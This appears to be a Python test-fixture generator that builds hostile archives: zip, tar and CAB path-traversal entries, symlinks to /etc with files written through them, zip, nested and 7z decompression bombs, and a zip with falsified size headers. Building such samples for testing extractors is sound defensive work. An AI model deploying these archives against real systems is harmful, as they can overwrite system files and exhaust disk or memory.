"""Build crafted hostile archives (traversal, symlink, bombs, lying headers, nested) into a directory."""
import os, struct, sys, tarfile, zipfile, subprocess, io
out = sys.argv[1]; os.makedirs(out, exist_ok=True); P = lambda n: os.path.join(out, n)

with zipfile.ZipFile(P("zipslip.zip"), "w") as z:           # traversal + absolute + backslash + legit
    z.writestr("../evil_dotdot.txt", "x"); z.writestr("/tmp/evil_abs.txt", "y"); z.writestr("a/../../evil_mid.txt", "z")
    z.writestr("ok/a.txt", "fine")
with zipfile.ZipFile(P("ziplink.zip"), "w") as z:           # symlink out, then a file written 'through' it
    zi = zipfile.ZipInfo("lnk"); zi.create_system = 3; zi.external_attr = (0o120777 << 16); z.writestr(zi, "/etc")
    z.writestr("lnk/passwd_overwrite", "pwned"); z.writestr("ok.txt", "fine")
with zipfile.ZipFile(P("zipbomb.zip"), "w", zipfile.ZIP_DEFLATED, compresslevel=9) as z:   # 3 GiB of zeros -> ~3 MB
    with z.open("zeros.bin", "w", force_zip64=True) as f:
        blk = b"\0" * (1 << 20)
        for _ in range(3072): f.write(blk)
with zipfile.ZipFile(P("zipmany.zip"), "w") as z:           # 60000 empty entries
    for i in range(60000): z.writestr(f"d/f{i}", b"")
with zipfile.ZipFile(P("zipdeep.zip"), "w") as z:           # 60-level directory nesting
    z.writestr("/".join(["d"] * 60) + "/f.txt", "deep")
def nest(level):                                           # zip-in-zip (4 copies per level), 6 levels, with a 20 MB zero leaf
    if level == 0:
        b = io.BytesIO()
        with zipfile.ZipFile(b, "w", zipfile.ZIP_DEFLATED) as z: z.writestr("leaf.bin", b"\0" * (20 << 20))
        return b.getvalue()
    inner = nest(level - 1); b = io.BytesIO()
    with zipfile.ZipFile(b, "w") as z:
        for i in range(4): z.writestr(f"n{i}.zip", inner)
    return b.getvalue()
open(P("zipnest.zip"), "wb").write(nest(6))
# lying header: 4 MiB real file whose central+local directory claim 10 bytes
with zipfile.ZipFile(P("_real.zip"), "w", zipfile.ZIP_STORED) as z: z.writestr("liar.bin", b"A" * (4 << 20))
b = bytearray(open(P("_real.zip"), "rb").read()); real = struct.pack("<I", 4 << 20)
b = bytes(b).replace(real, struct.pack("<I", 10)); open(P("ziplie.zip"), "wb").write(b); os.remove(P("_real.zip"))
# tar with traversal, absolute, symlink and hardlink (libarchive path used for rpm/cpio payloads)
with tarfile.open(P("evil.tar"), "w") as t:
    for n, data in (("../evil_tar_dotdot.txt", b"x"), ("/tmp/evil_tar_abs.txt", b"y"), ("ok/b.txt", b"fine")):
        ti = tarfile.TarInfo(n); ti.size = len(data); t.addfile(ti, io.BytesIO(data))
    ti = tarfile.TarInfo("lnk"); ti.type = tarfile.SYMTYPE; ti.linkname = "/etc"; t.addfile(ti)
    ti = tarfile.TarInfo("lnk/passwd2"); ti.size = 1; t.addfile(ti, io.BytesIO(b"p"))
# 7z bomb: 3 GiB zeros solid -> few KB
subprocess.run(f"head -c 3221225472 /dev/zero | 7z a -bd -mx=9 {P('7zbomb.7z')} -sizeros.bin >/dev/null", shell=True, check=True)
# CAB with traversal name, hand-built (store, 1 file, 1 folder)
def cab(name, data):
    nm = name.encode() + b"\0"; hdr = 36; fold = 8; off_files = hdr + fold; off_data = off_files + 16 + len(nm)
    cfdata = struct.pack("<IHH", 0, len(data), len(data)) + data
    total = off_data + len(cfdata)
    h = b"MSCF" + struct.pack("<IIIIIBBHHHHH", 0, total, 0, off_files, 0, 3, 1, 1, 1, 0, 0, 0)
    f = struct.pack("<IIHHHHH", 0, 0, 0, 0, 0, 0, 0)   # placeholder, rebuilt below
    folder = struct.pack("<IHH", off_data, 1, 0)
    cffile = struct.pack("<IIHHHH", len(data), 0, 0, 0x2021, 0x0000, 0x20) + nm
    return h + folder + cffile + cfdata
open(P("cabslip.cab"), "wb").write(cab("..\\..\\evil_cab.txt", b"cab-evil"))
print("built", sorted(os.listdir(out)))
